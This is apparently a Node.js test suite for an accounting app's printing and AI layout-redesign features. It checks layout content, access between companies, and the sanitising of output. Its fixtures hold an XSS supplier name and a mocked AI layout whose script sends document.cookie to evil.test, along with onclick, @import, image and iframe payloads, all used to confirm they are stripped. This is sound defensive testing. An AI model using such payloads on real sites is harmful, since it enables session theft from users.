'use strict';
const { test, before, after } = require('node:test'), assert = require('node:assert/strict');
const { startApp, client, mockAi, signup } = require('./helpers'), PR = require('../lib/printing');
let env, ai, admin, other, ids = {};
const put = (c, coll, id, data) => c.req('PUT', '/api/db/' + coll + '/' + id, data);
before(async()=>{
  ai = await mockAi(); env = await startApp(); admin = await signup(env.base, 'Karachi Traders', 'boss@kt.test'); other = await signup(env.base, 'Other Co', 'x@other.test');
  await put(admin, 'settings', 'company', { name:'Karachi Traders (Pvt) Ltd', taxId:'NTN-0099', address:'Shahrah-e-Faisal, Karachi' });
  await put(admin, 'settings', 'localization', { country:'PK', currency:'PKR', taxIdLabel:'NTN / STRN' });
  await put(admin, 'materials', 'm1', { name:'Steel Rod 10mm', unit:'KG' });
  await put(admin, 'suppliers', 's1', { name:'Alpha <script>alert(1)</script> Steel', taxId:'STRN-55', terms:'Net 30' });
  await put(admin, 'documents', 'po1', { type:'PO', number:'PO-20261216-0007', status:'APPROVED', total:90000, partnerId:'s1', createdAt:'2026-12-10T08:00:00Z', createdByName:'Sara Khan', lines:[{ materialId:'m1', qty:500, unitPrice:180 }],
    approval:{ levels:[{ label:'Procurement manager', status:'approved', byName:'Pat', at:'2026-12-10T10:00:00Z' }, { label:'General manager', status:'approved', byName:'Gina', at:'2026-12-10T11:00:00Z' }] } });
  await put(admin, 'documents', 'inv1', { type:'INV', number:'INV-20261212-0003', status:'POSTED', total:106200, netAmount:90000, taxAmount:16200, taxBreakdown:[{ code:'GST18', label:'Sales tax 18%', rate:18, base:90000, amount:16200 }], partnerId:'s1', sourceDocId:'po1', createdAt:'2026-12-12T08:00:00Z', lines:[{ materialId:'m1', qty:500, unitPrice:180 }] });
  await put(admin, 'documents', 'pay1', { type:'PAY', number:'PAY-20261216-0001', status:'POSTED', total:50000, cashAmount:50000, partnerId:'s1', sourceDocId:'inv1', valueDate:'2026-12-16', createdAt:'2026-12-16T09:00:00Z', notes:'chq 000123' });
  await put(admin, 'glAccounts', '6000', { code:'6000', name:'Rent Expense' }); await put(admin, 'glAccounts', '2000', { code:'2000', name:'Accrued Liabilities' });
  await put(admin, 'journalEntries', 'je1', { date:'2026-12-31', description:'Rent accrual', reference:'JV-0042', postedByName:'Accounts', lines:[{ account:'6000', debit:150000, credit:0 }, { account:'2000', debit:0, credit:150000 }] });
});
after(async()=>{ await env.stop(); ai.server.close(); });

test('every document prints from the company’s own data, on a page that cannot run scripts', async()=>{
  const r = await admin.req('GET', '/print/doc/po1');
  assert.equal(r.status, 200);
  const csp = r.headers.get('content-security-policy');
  assert.match(csp, /default-src 'none'/); assert.match(csp, /script-src 'nonce-[A-Za-z0-9+/=]+'/); assert.match(csp, /form-action 'none'/);
  for(const want of ['Karachi Traders (Pvt) Ltd', 'NTN / STRN: NTN-0099', 'Purchase Order', 'PO-20261216-0007', 'Steel Rod 10mm', '500 KG', '180.00', '90,000.00', 'Rupees Ninety Thousand Only', 'Prepared by', 'Sara Khan', 'Procurement manager', 'Gina'])
    assert.ok(r.text.includes(want), 'shows: ' + want);
  assert.ok(r.text.includes('Alpha &lt;script&gt;alert(1)&lt;/script&gt; Steel') && !r.text.includes('<script>alert(1)'), 'a hostile supplier name is printed as text');
  assert.ok(!/<script/.test(r.text), 'no script on a plain view');
  assert.match((await admin.req('GET', '/print/doc/po1?print=1')).text, /<script nonce="[^"]+">window\.addEventListener\('load'/, 'opening it to print adds only the page’s own print call');
  const inv = (await admin.req('GET', '/print/doc/inv1')).text;
  assert.ok(inv.includes('Sales tax 18%') && inv.includes('16,200.00') && inv.includes('106,200.00') && inv.includes('Against: Purchase Order PO-20261216-0007'), 'tax lines, totals and the order it came from');
  const pay = (await admin.req('GET', '/print/doc/pay1')).text; assert.ok(pay.includes('Payment Voucher') && pay.includes('Payment against INV-20261212-0003'), 'a payment prints as a payment voucher');
});
test('cheques, statements and journal vouchers', async()=>{
  const c = (await admin.req('GET', '/print/cheque/pay1')).text;
  assert.ok(c.includes('Rupees Fifty Thousand Only') && c.includes('16122026') && c.includes('A/C PAYEE ONLY') && c.includes('50,000.00/-'), 'the cheque: words, DDMMYYYY date, crossing, figures');
  assert.match(c, /@page\{size:203mm 89mm/);
  await put(admin, 'settings', 'cheque', { offsetX:3, offsetY:-2, wordsStyle:'southasian', crossing:false });
  const c2 = (await admin.req('GET', '/print/cheque/pay1')).text;
  assert.ok(c2.includes('left:27mm;top:21mm') && !c2.includes('A/C PAYEE ONLY'), 'calibration offsets move the fields; the crossing can be switched off');
  assert.equal((await admin.req('GET', '/print/cheque/po1')).status, 404, 'cheques print only from payments');
  const st = (await admin.req('GET', '/print/statement/ap/s1')).text;
  assert.ok(st.includes('Statement of Account') && st.includes('INV-20261212-0003') && st.includes('56,200.00') && st.includes('Total we owe'), 'the statement shows the invoice still 56,200.00 open after the 50,000 payment');
  const jv = (await admin.req('GET', '/print/journal/je1')).text;
  assert.ok(jv.includes('Journal Voucher') && jv.includes('JV-0042') && jv.includes('6000 — Rent Expense') && jv.includes('Rupees One Lakh Fifty Thousand Only'), 'a journal voucher, in lakh wording since the company chose it');
  for(const t of Object.keys(PR.TYPES)) assert.equal((await admin.req('GET', '/print/sample/' + t)).status, 200, 'a sample of every printout: ' + t);
});
test('another company cannot print your documents', async()=>{
  assert.equal((await other.req('GET', '/print/doc/po1')).status, 404);
  assert.equal((await other.req('GET', '/print/cheque/pay1')).status, 404);
  assert.ok(!(await other.req('GET', '/print/statement/ap/s1')).text.includes('INV-20261212-0003'));
});
test('the AI redesigns a layout from a description and a photo — and nothing unsafe survives', async()=>{
  await admin.req('POST', '/api/ai/settings', { provider:'compatible', baseUrl:ai.url, model:'vision-model', apiKey:'k' });
  const hostile = '<style>.x{color:navy} @import url(https://evil.test/x.css);</style><div class="x" onclick="steal()">BLUE LAYOUT {{doc.title}} {{doc.number}}</div>{{#each lines}}<p>{{item}} {{money amount}}</p>{{/each}}<script>fetch("https://evil.test/?c="+document.cookie)</script><img src="https://evil.test/track.png"><iframe src="https://evil.test"></iframe>';
  ai.queue.push(JSON.stringify({ html:hostile }));
  const png = Buffer.from('89504e470d0a1a0a', 'hex').toString('base64');
  const r = await admin.req('POST', '/api/print/design', { type:'PO', request:'Make it navy blue like our old forms', image:{ mediaType:'image/png', data:png } });
  assert.equal(r.status, 200, r.text);
  const sent = ai.requests.at(-1).body.messages;
  assert.match(sent[0].content, /You design print layouts for Ledgerline/);
  assert.equal(sent[1].content[0].type, 'text'); assert.match(sent[1].content[0].text, /LAYOUT FOR: Purchase Order/); assert.match(sent[1].content[0].text, /CURRENT LAYOUT/); assert.match(sent[1].content[0].text, /navy blue/);
  assert.equal(sent[1].content[1].image_url.url, 'data:image/png;base64,' + png, 'the photo is sent to the AI');
  const pv = await admin.req('GET', r.json.previewUrl);
  assert.equal(pv.status, 200); assert.ok(pv.text.includes('BLUE LAYOUT Purchase Order'), 'the preview uses sample data');
  for(const bad of ['onclick', 'evil.test', '<iframe', 'fetch(']) assert.ok(!pv.text.includes(bad), 'removed: ' + bad);
  assert.ok(!/<script/.test(pv.text), 'no script at all in a preview');
  const saved = await admin.req('POST', '/api/print/drafts/' + r.json.draftId + '/save', {}); assert.equal(saved.json.version, 1);
  assert.ok((await admin.req('GET', '/print/doc/po1')).text.includes('BLUE LAYOUT Purchase Order PO-20261216-0007'), 'the saved layout is now used for real purchase orders');
  assert.ok(!(await other.req('GET', '/print/sample/PO')).text.includes('BLUE LAYOUT'), 'only for this company');
});
test('changing again, history, restore, and back to standard', async()=>{
  ai.queue.push(JSON.stringify({ html:'<div>GREEN LAYOUT {{doc.number}}</div>' }));
  const r = await admin.req('POST', '/api/print/design', { type:'PO', request:'Now make it green' }); assert.equal(r.status, 200);
  assert.match(ai.requests.at(-1).body.messages[1].content, /BLUE LAYOUT/, 'the AI is given the current layout to change');
  await admin.req('POST', '/api/print/drafts/' + r.json.draftId + '/save', {});
  assert.deepEqual((await admin.req('GET', '/api/print/PO/versions')).json.versions.map(v=>v.version), [2, 1]);
  assert.equal((await admin.req('POST', '/api/print/PO/restore', { version:1 })).json.version, 3);
  assert.ok((await admin.req('GET', '/print/doc/po1')).text.includes('BLUE LAYOUT'));
  await admin.req('POST', '/api/print/PO/reset', {});
  const back = (await admin.req('GET', '/print/doc/po1')).text; assert.ok(!back.includes('BLUE LAYOUT') && back.includes('Rupees Ninety Thousand Only'), 'back to the standard layout');
  const types = (await admin.req('GET', '/api/print/types')).json.types; assert.equal(types.find(t=>t.type === 'PO').custom, false);
});
test('a broken layout is retried once; a useless one is refused; bad pictures are refused', async()=>{
  ai.queue.push(JSON.stringify({ html:'{{#each lines}}<p>{{item}}' }), JSON.stringify({ html:'<p>{{doc.number}} fixed</p>' }));
  const r = await admin.req('POST', '/api/print/design', { type:'SINV', request:'Something simple' });
  assert.equal(r.status, 200); assert.match(ai.requests.at(-1).body.messages[1].content, /PREVIOUS ANSWER HAD A PROBLEM: A “\{\{#each\}\}” block is never closed/);
  ai.queue.push(JSON.stringify({ html:'<p>No data at all</p>' }), JSON.stringify({ html:'<p>Still nothing</p>' }));
  const r2 = await admin.req('POST', '/api/print/design', { type:'SINV', request:'Something else' }); assert.equal(r2.status, 422); assert.match(r2.json.error, /no placeholders/);
  assert.equal((await admin.req('POST', '/api/print/design', { type:'SINV', request:'x', image:{ mediaType:'application/pdf', data:'AAAA' } })).status, 400);
  assert.equal((await admin.req('POST', '/api/print/design', { type:'nonsense', request:'something long enough' })).status, 400);
});
test('Claude receives the photo in its own format', async()=>{
  await admin.req('POST', '/api/ai/settings', { provider:'anthropic', baseUrl:ai.url, model:'claude-sonnet-5-5', apiKey:'sk-ant' });
  ai.queue.push(JSON.stringify({ html:'<p>{{cheque.payee}}</p>' }));
  const r = await admin.req('POST', '/api/print/design', { type:'cheque', request:'Match our Meezan Bank leaf', image:{ mediaType:'image/jpeg', data:'/9j/4AAQ' } });
  assert.equal(r.status, 200, r.text);
  const c = ai.requests.at(-1).body.messages[0].content;
  assert.equal(c[0].type, 'image'); assert.deepEqual(c[0].source, { type:'base64', media_type:'image/jpeg', data:'/9j/4AAQ' }); assert.match(c[1].text, /Meezan/);
});
test('members print, but only administrators change layouts', async()=>{
  const inv = (await admin.req('POST', '/api/team/invite', { email:'m@kt.test' })).json, mem = client(env.base);
  await mem.req('POST', '/api/invite/accept', { token:inv.link.split('/').pop(), name:'Mem Ber', password:'member pass 12' });
  assert.equal((await mem.req('GET', '/print/doc/po1')).status, 200);
  assert.equal((await mem.req('GET', '/api/print/types')).json.canDesign, false);
  assert.equal((await mem.req('POST', '/api/print/design', { type:'PO', request:'change it please' })).status, 403);
  assert.equal((await mem.req('POST', '/api/print/PO/reset', {})).status, 403);
});
test('ready-made CRM, Projects and Maintenance add-ons install with one click', async()=>{
  const list = (await admin.req('GET', '/api/ai/addons')).json;
  assert.deepEqual(list.starters.map(s=>s.key), ['crm','projects','maintenance'], 'HR is built in now (People & Payroll), so it is no longer an add-on'); assert.ok(list.starters.every(s=>!s.installed));
  assert.equal((await admin.req('POST', '/api/ai/addons/starter/crm', {})).status, 200);
  assert.equal((await admin.req('POST', '/api/ai/addons/starter/crm', {})).status, 409, 'not twice');
  assert.equal((await admin.req('POST', '/api/ai/addons/starter/projects', {})).status, 200);
  const views = (await admin.req('GET', '/api/db/addonViews')).json.docs.map(d=>d.data).filter(v=>!v.removed);
  assert.ok(views.some(v=>v.label === 'Leads' && v.roles.includes('Sales')) && views.some(v=>v.label === 'Timesheets' && v.roles.includes('Requester')), 'Leads for Sales, Timesheets for everyone who requests');
  const after = (await admin.req('GET', '/api/ai/addons')).json;
  assert.ok(after.starters.find(s=>s.key === 'crm').installed && after.addons.some(a=>a.name === 'Projects & Timesheets'));
  const hr = after.addons.find(a=>a.name.startsWith('Projects'));
  assert.equal((await admin.req('GET', '/api/ai/addons/' + hr.folderId + '/versions')).json.versions.length, 1, 'it has a history, so “Change with AI” works on it');
  assert.equal((await admin.req('POST', '/api/ai/addons/starter/nope', {})).status, 404);
});
test('payslips print on the server from the payroll, one page per person', async()=>{
  await put(admin, 'payrollRuns', 'run1', { period:'2026-12', status:'POSTED', totals:{ net:180505 }, lines:[
    { employeeId:'e1', name:'Ayesha Khan', employeeNo:'E-001', designation:'Accountant', days:31, worked:31, unpaid:0, earnings:[{ name:'Basic salary', amount:150000, taxable:true }, { name:'Medical', amount:15000, taxable:false }], tax:12000, contributions:[{ name:'Provident fund', employee:12495, employer:12495 }], deductions:[{ name:'Loan instalment', amount:5000 }], gross:165000, net:135505, paymentMethod:'bank', bankAccount:'PK00 MEZN' },
    { employeeId:'e2', name:'Bilal Ahmed', employeeNo:'E-002', days:31, worked:16, unpaid:0, earnings:[{ name:'Basic salary', amount:51612.9, taxable:true }], tax:0, contributions:[], deductions:[], gross:51612.9, net:51612.9, paymentMethod:'cash' } ] });
  const one = (await admin.req('GET', '/print/payslip/run1/e1')).text;
  for(const want of ['Payslip', '2026-12', 'Ayesha Khan', 'Medical (not taxable)', 'Income tax', '12,000.00', 'Provident fund', 'Loan instalment', '135,505.00', 'Rupees One Lakh Thirty Five Thousand Five Hundred Five Only']) assert.ok(one.includes(want), 'payslip shows: ' + want);
  const both = (await admin.req('GET', '/print/payslip/run1')).text;
  assert.equal((both.match(/page-break-after:always/g) || []).length, 2); assert.ok(both.includes('Bilal Ahmed') && both.includes('Days paid: 16 of 31'));
  assert.equal((await other.req('GET', '/print/payslip/run1/e1')).status, 404, 'another company cannot print them');
  assert.equal((await admin.req('GET', '/print/sample/payslip')).status, 200, 'the payslip layout has a sample, so it can be redesigned with AI like any other');
});
